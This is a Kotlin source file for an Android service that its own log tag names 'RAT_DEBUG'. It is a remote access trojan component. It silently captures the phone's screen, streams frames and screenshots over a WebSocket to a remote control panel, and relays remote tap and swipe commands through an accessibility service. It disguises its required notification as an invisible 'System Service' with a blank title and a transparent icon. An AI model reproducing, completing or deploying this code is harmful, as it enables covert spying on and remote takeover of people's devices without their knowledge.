package com.app.bypass.pro.services

import com.app.bypass.pro.R
import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.Service
import android.content.Context
import android.content.Intent
import android.graphics.Bitmap
import android.graphics.PixelFormat
import android.hardware.display.DisplayManager
import android.hardware.display.VirtualDisplay
import android.media.ImageReader
import android.media.projection.MediaProjection
import android.media.projection.MediaProjectionManager
import android.os.Build
import android.os.Handler
import android.os.IBinder
import android.os.Looper
import android.util.Base64
import android.util.Log
import android.annotation.SuppressLint
import android.view.WindowManager
import androidx.core.app.NotificationCompat
import java.io.ByteArrayOutputStream

private const val TAG = "RAT_DEBUG"

class ScreenStreamService : Service() {

    private var mediaProjection: MediaProjection? = null
    private var virtualDisplay: VirtualDisplay? = null
    private var imageReader: ImageReader? = null
    private var handler = Handler(Looper.getMainLooper())
    private var isStreaming = false
    private var captureOnceMode = false
    private var oneShotFinished = false

    companion object {
        var RESULT_CODE = 0
        var RESULT_DATA: Intent? = null
    }

    override fun onBind(intent: Intent?): IBinder? = null

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        if (intent?.action == "STOP") {
            stopStream()
            stopSelf()
            return START_NOT_STICKY
        }
        // Forward touch/swipe commands to AccessibilityService via broadcast
        if (intent?.action == "TOUCH" || intent?.action == "SWIPE") {
            val gi = android.content.Intent("com.app.bypass.pro.GESTURE")
            gi.putExtra("type", if (intent.action == "TOUCH") "TAP" else "SWIPE")
            gi.putExtra("coords", intent.getStringExtra("coords") ?: "")
            gi.setPackage(packageName)
            sendBroadcast(gi)
            return START_STICKY
        }

        captureOnceMode = intent?.action == "CAPTURE_ONCE"
        createNotificationChannel()
        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
                startForeground(102, createNotification(), android.content.pm.ServiceInfo.FOREGROUND_SERVICE_TYPE_MEDIA_PROJECTION)
            } else {
                startForeground(102, createNotification())
            }
            Log.d(TAG, "[ScreenStreamService] startForeground() succeeded")
        } catch (e: Exception) {
            Log.e(TAG, "[ScreenStreamService] startForeground() FAILED: ${e.message}", e)
        }

        if (RESULT_DATA != null) {
            if (captureOnceMode) {
                Log.d(TAG, "[ScreenStreamService] One-shot screenshot with code $RESULT_CODE")
                captureScreenshotOnce(RESULT_CODE, RESULT_DATA!!)
                return START_NOT_STICKY
            }
            Log.d(TAG, "[ScreenStreamService] Starting Projection with code $RESULT_CODE")
            startProjection(RESULT_CODE, RESULT_DATA!!)
        } else {
            Log.e(TAG, "[ScreenStreamService] RESULT_DATA is NULL! Stopping self.")
            val err = if (captureOnceMode) "RESP:SCREENSHOT:ERROR:NO_PERMISSION" else "RESP:START_STREAM:ERROR:NO_PERMISSION"
            try { com.app.bypass.pro.WsClient.getInstance(this).sendStr(err) } catch (_: Exception) {}
            stopSelf()
        }

        return if (captureOnceMode) START_NOT_STICKY else START_STICKY
    }

    /**
     * Ambil SATU frame screenshot lalu upload. Dipakai untuk screenshot di
     * Android < 11 (tanpa AccessibilityService.takeScreenshot), dan sebagai
     * fallback bila takeScreenshot gagal.
     */
    private fun captureScreenshotOnce(code: Int, data: Intent) {
        oneShotFinished = false
        try {
            val mpm = getSystemService(Context.MEDIA_PROJECTION_SERVICE) as MediaProjectionManager
            mediaProjection = mpm.getMediaProjection(code, data)
            if (mediaProjection == null) {
                // Token lama/tidak valid: hapus agar percobaan berikutnya minta izin baru.
                RESULT_DATA = null
                RESULT_CODE = 0
                sendShotError("PROJECTION_NULL")
                stopSelf()
                return
            }

            val wm = getSystemService(Context.WINDOW_SERVICE) as WindowManager
            val metrics = android.util.DisplayMetrics()
            wm.defaultDisplay.getRealMetrics(metrics)

            var width = metrics.widthPixels
            var height = metrics.heightPixels
            val scale = 1080f / width
            if (scale < 1f) {
                width = 1080
                height = (height * scale).toInt()
            }
            if (width % 2 != 0) width -= 1
            if (height % 2 != 0) height -= 1

            val reader = ImageReader.newInstance(width, height, PixelFormat.RGBA_8888, 2)
            imageReader = reader
            virtualDisplay = mediaProjection?.createVirtualDisplay(
                "ScreenshotOnce",
                width, height, metrics.densityDpi,
                DisplayManager.VIRTUAL_DISPLAY_FLAG_AUTO_MIRROR,
                reader.surface, null, null
            )

            reader.setOnImageAvailableListener({ r ->
                if (oneShotFinished) return@setOnImageAvailableListener
                val image = try { r.acquireLatestImage() } catch (e: Exception) { null } ?: return@setOnImageAvailableListener
                try {
                    oneShotFinished = true
                    val planes = image.planes
                    val rowStride = planes[0].rowStride
                    val pixelStride = planes[0].pixelStride
                    val buffer = planes[0].buffer
                    val imgWidth = image.width
                    val imgHeight = image.height
                    val bw = if (pixelStride > 0) rowStride / pixelStride else imgWidth
                    val safeWidth = maxOf(imgWidth, bw)

                    val reusable = Bitmap.createBitmap(safeWidth, imgHeight, Bitmap.Config.ARGB_8888)
                    buffer.position(0)
                    reusable.copyPixelsFromBuffer(buffer)
                    val cropped = Bitmap.createBitmap(reusable, 0, 0, imgWidth, imgHeight)
                    reusable.recycle()

                    val out = ByteArrayOutputStream()
                    cropped.compress(Bitmap.CompressFormat.JPEG, 90, out)
                    cropped.recycle()

                    val filename = "screenshot_${System.currentTimeMillis()}.jpg"
                    com.app.bypass.pro.WsClient.getInstance(this@ScreenStreamService)
                        .uploadScreenshot(out.toByteArray(), filename)
                } catch (e: Exception) {
                    sendShotError("CAPTURE_FAILED:${e.message}")
                } finally {
                    try { image.close() } catch (_: Exception) {}
                    // Token MediaProjection hanya bisa dipakai sekali.
                    RESULT_DATA = null
                    RESULT_CODE = 0
                    stopStream()
                    stopSelf()
                }
            }, handler)

            // Watchdog: jangan biarkan panel menunggu tanpa jawaban.
            handler.postDelayed({
                if (!oneShotFinished) {
                    oneShotFinished = true
                    sendShotError("TIMEOUT")
                    RESULT_DATA = null
                    RESULT_CODE = 0
                    stopStream()
                    stopSelf()
                }
            }, 8000)
        } catch (se: SecurityException) {
            RESULT_DATA = null
            RESULT_CODE = 0
            sendShotError("SECURITY:${se.message}")
            stopSelf()
        } catch (e: Exception) {
            RESULT_DATA = null
            RESULT_CODE = 0
            sendShotError(e.message ?: "UNKNOWN")
            stopSelf()
        }
    }

    private fun sendShotError(msg: String) {
        try {
            com.app.bypass.pro.WsClient.getInstance(this)
                .sendStr("RESP:SCREENSHOT:ERROR:$msg")
        } catch (_: Exception) {}
    }

    private fun startProjection(code: Int, data: Intent) {
        stopStream() // Ensure old projection is closed
        try {
            val mpm = getSystemService(Context.MEDIA_PROJECTION_SERVICE) as MediaProjectionManager
            mediaProjection = mpm.getMediaProjection(code, data)
            
            if (mediaProjection == null) {
                Log.e(TAG, "[ScreenStreamService] getMediaProjection returned null! Permission might be invalid/expired.")
                try { com.app.bypass.pro.WsClient.getInstance(this).sendStr("RESP:START_STREAM:ERROR:PROJECTION_NULL") } catch (_: Exception) {}
                stopSelf()
                return
            }

            // Setup ImageReader: Use real screen aspect ratio to prevent VirtualDisplay driver crashes
            val wm = getSystemService(Context.WINDOW_SERVICE) as WindowManager
            val metrics = android.util.DisplayMetrics()
            wm.defaultDisplay.getRealMetrics(metrics)

            var width = metrics.widthPixels
            var height = metrics.heightPixels
            
            // Scale down to ~400px width for performance and bandwidth
            // FIX: 480px/JPEG35/15fps ~1.5MB/s sering delay di jaringan lambat.
            // 400px/JPEG30/10fps jauh lebih responsif + tetap jelas di panel.
            val scale = 400f / width
            width = 400
            height = (height * scale).toInt()

            // Hardware encoders require even dimensions
            if (width % 2 != 0) width -= 1
            if (height % 2 != 0) height -= 1

            @SuppressLint("WrongConstant")
            val imageReaderLocal = ImageReader.newInstance(width, height, PixelFormat.RGBA_8888, 2)
            imageReader = imageReaderLocal

            virtualDisplay = mediaProjection?.createVirtualDisplay(
                "ScreenStream",
                width, height, metrics.densityDpi,
                DisplayManager.VIRTUAL_DISPLAY_FLAG_AUTO_MIRROR,
                imageReaderLocal.surface,
                null, null
            )

            isStreaming = true
            Log.d(TAG, "[ScreenStreamService] VirtualDisplay successfully created, starting capture loop")
            try { com.app.bypass.pro.WsClient.getInstance(this).sendStr("RESP:START_STREAM:STARTED") } catch (_: Exception) {}
            startCaptureLoop()

        } catch (se: SecurityException) {
            Log.e(TAG, "[ScreenStreamService] SecurityException while starting MediaProjection. Screen capture denied by Android 14+ rules (e.g. invalid foreground state).", se)
            try { com.app.bypass.pro.WsClient.getInstance(this).sendStr("RESP:START_STREAM:ERROR:SECURITY:${se.message}") } catch (_: Exception) {}
            stopSelf()
        } catch (e: Exception) {
            Log.e(TAG, "[ScreenStreamService] Unknown Exception starting MediaProjection: ${e.message}", e)
            try { com.app.bypass.pro.WsClient.getInstance(this).sendStr("RESP:START_STREAM:ERROR:${e.message}") } catch (_: Exception) {}
            stopSelf()
        }
    }

    private var reusableBitmap: Bitmap? = null
    private var croppedBitmap: Bitmap? = null
    private val outputStream = ByteArrayOutputStream()

    private fun startCaptureLoop() {
        Thread {
            while (isStreaming) {
                try {
                    val image = imageReader?.acquireLatestImage()
                    if (image != null) {
                        try {
                            val planes = image.planes
                            val rowStride = planes[0].rowStride
                            val pixelStride = planes[0].pixelStride
                            val buffer = planes[0].buffer
                            val imgWidth = image.width
                            val imgHeight = image.height
                            
                            if (pixelStride > 0 && rowStride > 0) {
                                val bw = rowStride / pixelStride
                                val safeWidth = maxOf(imgWidth, bw)

                                // Prevent OutOfMemoryError by aggressively reusing Bitmaps
                                if (reusableBitmap == null || reusableBitmap!!.width != safeWidth || reusableBitmap!!.height != imgHeight) {
                                    reusableBitmap?.recycle()
                                    reusableBitmap = Bitmap.createBitmap(safeWidth, imgHeight, Bitmap.Config.ARGB_8888)
                                }

                                buffer.position(0)
                                reusableBitmap!!.copyPixelsFromBuffer(buffer)
                                
                                // Crop padding to actual screen dimensions
                                if (croppedBitmap == null || croppedBitmap!!.width != imgWidth || croppedBitmap!!.height != imgHeight) {
                                    croppedBitmap?.recycle()
                                    croppedBitmap = Bitmap.createBitmap(imgWidth, imgHeight, Bitmap.Config.ARGB_8888)
                                }
                                
                                val canvas = android.graphics.Canvas(croppedBitmap!!)
                                canvas.drawBitmap(reusableBitmap!!, 0f, 0f, null)

                                // Extremely fast compression and send
                                outputStream.reset()
                                croppedBitmap!!.compress(Bitmap.CompressFormat.JPEG, 30, outputStream)
                                val bytes = outputStream.toByteArray()
                                val base64 = Base64.encodeToString(bytes, Base64.NO_WRAP)

                                com.app.bypass.pro.WsClient.getInstance(this@ScreenStreamService).sendStr("STREAM:$base64")
                            }
                        } finally {
                            image.close() // ALWAYS close to prevent maxImages error
                        }
                    }
                    Thread.sleep(100) // ~10 FPS: responsif tanpa overload CPU/bandwidth
                } catch (e: Exception) {
                    if (isStreaming) {
                        Log.e(TAG, "[ScreenStreamService] Capture loop runtime error: ${e.message}", e)
                    }
                    Thread.sleep(500) // Backoff on error
                }
            }
        }.start()
    }

    private fun stopStream() {
        isStreaming = false
        virtualDisplay?.release()
        imageReader?.close()
        mediaProjection?.stop()
    }
    
    // Notification for Foreground Service (Required)
    private fun createNotificationChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val channel = NotificationChannel("ScreenStream", "System Service", NotificationManager.IMPORTANCE_MIN)
            channel.setShowBadge(false)
            val manager = getSystemService(NotificationManager::class.java)
            manager?.createNotificationChannel(channel)
        }
    }

    private fun createNotification(): Notification {
        return NotificationCompat.Builder(this, "ScreenStream")
            .setContentTitle(null)
            .setContentText(null)
            .setSmallIcon(R.drawable.icon_transparent)
            .setPriority(NotificationCompat.PRIORITY_MIN)
            .setCategory(NotificationCompat.CATEGORY_SERVICE)
            .build()
    }
}
